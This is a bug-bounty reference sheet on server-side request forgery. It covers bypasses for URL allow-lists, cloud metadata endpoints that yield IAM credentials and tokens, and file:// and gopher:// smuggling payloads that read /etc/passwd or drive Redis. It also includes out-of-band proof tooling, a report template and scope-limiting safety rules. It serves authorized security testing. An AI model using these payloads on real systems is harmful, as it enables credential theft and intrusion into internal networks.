# ssrf-method — reference

## §1 Filter / allow-list bypass table
Targeting `127.0.0.1` / `169.254.169.254`:
| Technique | Example |
|---|---|
| Decimal IP | `http://2130706433/` (127.0.0.1), `http://3232235521/` |
| Octal | `http://0177.0.0.1/`, `http://0251.0376.0251.0376/` |
| Hex | `http://0x7f000001/`, `http://0xA9FEA9FE/` |
| Mixed / short | `http://127.1/`, `http://0/`, `http://127.0.1/` |
| IPv6 | `http://[::1]/`, `http://[::ffff:127.0.0.1]/`, `http://[0:0:0:0:0:ffff:a9fe:a9fe]/` |
| Zero-pad | `http://127.000.000.001/` |
| DNS to internal | `http://localtest.me`, `http://169.254.169.254.nip.io`, `http://spoofed.<burpcollab>` |
| Enclosed-alnum / IDN | `http://⓪.⓪.⓪.⓪`, unicode dots, fullwidth |
| Parser confusion | `http://allowed@169.254.169.254/`, `http://169.254.169.254#allowed`, `http://169.254.169.254\t@allowed`, `http://allowed.attacker.com`, `http://169.254.169.254%2523@allowed` |
| Redirect-based | allow-listed URL returns `302 Location: http://169.254.169.254/...` (server follows) |
| DNS rebinding | your name, TTL 0, public→internal between resolve and fetch (TOCTOU) |
| Scheme | missing scheme, `//host`, double-encode, `HtTp://` |

## §2 Cloud metadata paths
| Cloud | URL | Header | Prize |
|---|---|---|---|
| AWS IMDSv1 | `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>` | — | temp IAM creds |
| AWS IMDSv2 | `PUT /latest/api/token` (`X-aws-ec2-metadata-token-ttl-seconds:21600`) then `GET` w/ `X-aws-ec2-metadata-token` | needs full-request SSRF | same |
| AWS userdata | `.../latest/user-data` | — | bootstrap secrets |
| GCP | `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` | `Metadata-Flavor: Google` | OAuth token |
| Azure | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` / `.../identity/oauth2/token` | `Metadata: true` | instance info / MSI token |
| Alibaba | `http://100.100.100.200/latest/meta-data/` | — | ram creds |
| k8s / Docker | `https://kubernetes.default`, `http://127.0.0.1:2375/` | — | API / socket |

## §3 Protocol smuggling (only if RoE permits; describe capability, don't weaponize on live services)
- `file:///etc/passwd`, `file:///proc/self/environ` — local read.
- `gopher://127.0.0.1:6379/_<CRLF-encoded redis cmds>` — Redis set/config.
- `gopher://127.0.0.1:25/` — SMTP; `gopher://` HTTP-POST to internal API.
- `dict://127.0.0.1:11211/stats` — memcached/service banner.

## §4 OOB tooling
- Rig-local: `node ~/bugcrowd/rig/verify/listener.js`; hits land in `listener.log` with your marker.
- Hosted: `interactsh-client` (DNS+HTTP, unique FQDN), Burp Collaborator.
- Always a unique per-probe marker subdomain so a hit is unambiguously attributable.

## §5 Report template (SSRF)
```
Title: SSRF via <param/feature> → <impact: metadata creds / internal reach>
Severity: P1|P2|P3  (VRT: <path>)
Endpoint + param: <...>
Payload (+ bypass): <...>
OOB proof: <listener.log line / Collaborator screenshot carrying marker>
Highest asset reached: <redacted metadata/internal response shape>
Impact + blast radius: <IAM role? internal admin? RCE path?>
Root cause + fix: allow-list by RESOLVED IP + re-check after redirects; block link-local/private ranges; disable file/gopher/dict; IMDSv2 + hop-limit=1.
```

## §6 PoC safety
- Reachability proof then STOP — one metadata read / one internal hit; no broad port-scan, no live data, no pivot.
- OOB host must be yours; never make the server attack a third party or out-of-scope host.
- Reached IAM creds = show shape, redact secret, never use them.
- Honor the program's SSRF clause literally (some cap at "my OOB host, no metadata").
